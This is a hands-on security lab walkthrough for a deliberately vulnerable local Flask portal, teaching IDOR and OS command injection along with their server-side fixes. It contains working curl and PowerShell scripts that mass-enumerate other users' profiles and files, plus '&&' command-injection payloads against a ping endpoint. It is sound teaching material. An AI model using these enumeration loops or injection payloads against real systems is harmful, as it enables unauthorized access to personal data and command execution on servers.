# Lab: Exploiting & Defending IDOR and OS Command Injection

**Target Application:** CorpPortal (Internal Employee Workspace & IT Helpdesk)

**Tech Stack:** Python 3, Flask, SQLite

**URL:** `http://127.0.0.1:5000`

## 1. Lab Overview & Objectives

This lab provides hands-on, command-line experience with two critical web application vulnerabilities:

* **IDOR (Insecure Direct Object Reference)** — *OWASP Top 10:2025 A01 (Broken Access Control)*

* **OS Command Injection** — *OWASP Top 10:2025 A05 (Injection)*

By the end of this lab, you will be able to:

1. Identify and exploit **IDOR** in both hidden JSON API bodies (`POST`) and visible URL query parameters (`GET`).

2. Perform automated mass enumeration using **command-line tools (PowerShell / cURL)** without relying on external GUI proxies.

3. Identify and exploit **OS Command Injection** by bypassing client-side validation.

4. Verify server-side mitigations using **`SECURE MODE`** and inspect blocked events in the **Security Audit Log**.

## 2. Application Layout

To keep all features realistic within a single enterprise portal, the application is organized into three logical workspaces:

| Workspace | Route | Feature | Security Focus |
| :--- | :--- | :--- | :--- |
| **Employee Workspace** | `/profile` | Personal Profile (`POST /api/profile`) | Hidden IDOR in JSON body |
| **Employee Workspace** | `/drive` | Document Storage (`GET /drive/download`) | Visible IDOR in URL query parameter |
| **IT Helpdesk** | `/network-check` | Network Connectivity Check (`POST /api/ping`) | OS Command Injection (Client-side validation bypass) |
| **Security & Admin** | `/logs` | Security Audit Log | Real-time monitoring of `ALLOWED` / `BLOCKED` events |

A global mode toggle (**`VULNERABLE MODE`** ↔ **`SECURE MODE`**) is located on the top navigation bar.

## 3. Environment Setup

### 3.1. Start the Lab Application

Open a terminal in the project root directory and run:

```bash
pip install flask
python seed_db.py
python app.py
```

Open your browser and navigate to `http://127.0.0.1:5000`.

### 3.2. Test Credentials

* **Standard Employee (Attacker Account, `id=1`):** `hai` / `hai123`

* **Manager / Target Account (`id=2`):** `an` / `an123`

* **Initial State:** Ensure the navbar toggle is set to **`VULNERABLE MODE`**.

## 4. Exploitation Walkthrough (CLI-Only)

Using the command line lets you inspect raw HTTP requests, session cookies, status codes, and automate mass enumeration directly from your terminal.

### Task 1: IDOR via Hidden JSON Parameter (`POST /api/profile`)

Authenticate as `hai`, capture the session cookie, and enumerate `user_id` values from `1` to `30`.

**Windows PowerShell:**

```powershell
# 1. Authenticate and store the session cookie
$session = New-Object Microsoft.PowerShell.Commands.WebRequestSession
Invoke-WebRequest -Uri "http://127.0.0.1:5000/login" -Method POST -Body @{username="hai"; password="hai123"} -WebSession $session | Out-Null

# 2. Single unauthorized request (targeting Manager 'an', id=2)
$singleBody = @{user_id = 2} | ConvertTo-Json
Invoke-RestMethod -Uri "http://127.0.0.1:5000/api/profile" -Method POST -Body $singleBody -ContentType "application/json" -WebSession $session

# 3. Mass enumerate employee profiles (ID 1 to 30)
1..30 | ForEach-Object {
    $id = $_
    $body = @{user_id = $id} | ConvertTo-Json
    try {
        $res = Invoke-RestMethod -Uri "http://127.0.0.1:5000/api/profile" -Method POST -Body $body -ContentType "application/json" -WebSession $session
        Write-Host ("ID {0:D2} -> [200 OK] {1} | Dept: {2} | Salary: {3}" -f $id, $res.full_name, $res.department, $res.salary) -ForegroundColor Green
    } catch {
        Write-Host ("ID {0:D2} -> [403 BLOCKED] Access denied" -f $id) -ForegroundColor Red
    }
}
```

**Linux / macOS / Git Bash:**

```bash
# 1. Authenticate and save cookie
curl -s -c cookies.txt -d "username=hai&password=hai123" http://127.0.0.1:5000/login -o /dev/null

# 2. Single unauthorized request (targeting Manager 'an', id=2)
curl -s -b cookies.txt -X POST http://127.0.0.1:5000/api/profile \
     -H "Content-Type: application/json" \
     -d '{"user_id": 2}'
echo ""

# 3. Mass enumerate employee profiles (ID 1 to 30)
for i in $(seq 1 30); do
  echo -n "ID $i -> "
  curl -s -b cookies.txt -X POST http://127.0.0.1:5000/api/profile \
       -H "Content-Type: application/json" \
       -d "{\"user_id\": $i}"
  echo ""
done
```

### Task 2: IDOR via URL Parameter (`GET /drive/download`)

Download another employee's document directly or iterate `file_id` from `1` to `45` to extract the entire document repository.

**Windows PowerShell:**

```powershell
# 1. Single unauthorized download (file_id=3)
Invoke-WebRequest -Uri "http://127.0.0.1:5000/drive/download?file_id=3" -WebSession $session -UseBasicParsing | Select-Object -ExpandProperty Content

# 2. Mass enumerate documents (file_id 1 to 45)
1..45 | ForEach-Object {
    $fid = $_
    try {
        $r = Invoke-WebRequest -Uri "http://127.0.0.1:5000/drive/download?file_id=$fid" -WebSession $session -UseBasicParsing
        Write-Host ("File ID {0:D2} -> [{1}] {2}" -f $fid, $r.StatusCode, $r.Content.Trim()) -ForegroundColor Cyan
    } catch {
        Write-Host ("File ID {0:D2} -> [403 BLOCKED] Access denied" -f $fid) -ForegroundColor Red
    }
}
```

**Linux / macOS / Git Bash:**

```bash
# 1. Single unauthorized download (file_id=3)
curl -s -b cookies.txt "http://127.0.0.1:5000/drive/download?file_id=3"
echo ""

# 2. Mass enumerate documents (file_id 1 to 45)
for i in $(seq 1 45); do
  echo "=== File ID $i ==="
  curl -s -b cookies.txt "http://127.0.0.1:5000/drive/download?file_id=$i"
  echo ""
done
```

### Task 3: OS Command Injection (`POST /api/ping`)

The IT Helpdesk `/network-check` page performs basic input validation in JavaScript on the client side. Calling the API directly from the terminal bypasses this check and injects OS command separators (`&&`).

**Windows PowerShell:**

```powershell
$payload = @{host = "127.0.0.1 && type system_info.txt"} | ConvertTo-Json
try {
    $res = Invoke-RestMethod -Uri "http://127.0.0.1:5000/api/ping" -Method POST -Body $payload -ContentType "application/json" -WebSession $session
    Write-Host $res.output -ForegroundColor Yellow
} catch {
    Write-Host "[400 BAD REQUEST] Blocked by server-side validation" -ForegroundColor Red
}
``` 

**Linux / macOS / Git Bash:**

```bash
curl -s -b cookies.txt -X POST http://127.0.0.1:5000/api/ping \
     -H "Content-Type: application/json" \
     -d '{"host": "127.0.0.1 && cat system_info.txt"}'
```

> **Note:** You can also test `whoami`, `dir` (Windows), or `ls` (Linux/macOS) to inspect the server execution context.

## 5. Defense Verification (`SECURE MODE`)

1. Click the toggle button on the top navigation bar to switch to **`SECURE MODE`**.

2. Re-run the CLI commands from **Section 4** (press the up arrow `↑` in your terminal to repeat them quickly).

3. Confirm the expected defensive behaviors:

   * `POST /api/profile` → **`403 Forbidden`** (server verifies requested `user_id == session['user_id']`).

   * `GET /drive/download` → **`403 Forbidden` / `404 Not Found`** (server checks `owner_id` and uses non-guessable `UUIDv4` identifiers).

   * `POST /api/ping` → **`400 Bad Request`** (server enforces strict allowlist regex validation and runs subprocess with `shell=False`).

4. Open **`/logs`** in your browser to verify that all unauthorized attempts are logged as **`BLOCKED`**.

## 6. Lab Report Questions

1. Why does relying on client-side (JavaScript) input validation fail to stop OS Command Injection?

2. Why is using `UUIDv4` alone insufficient to fix IDOR without server-side ownership checks?

3. Explain the difference between **Authentication** and **Authorization** using the `POST /api/profile` vulnerability as an example.

4. How does switching from `shell=True` to `shell=False` with an argument array prevent command separator injection?
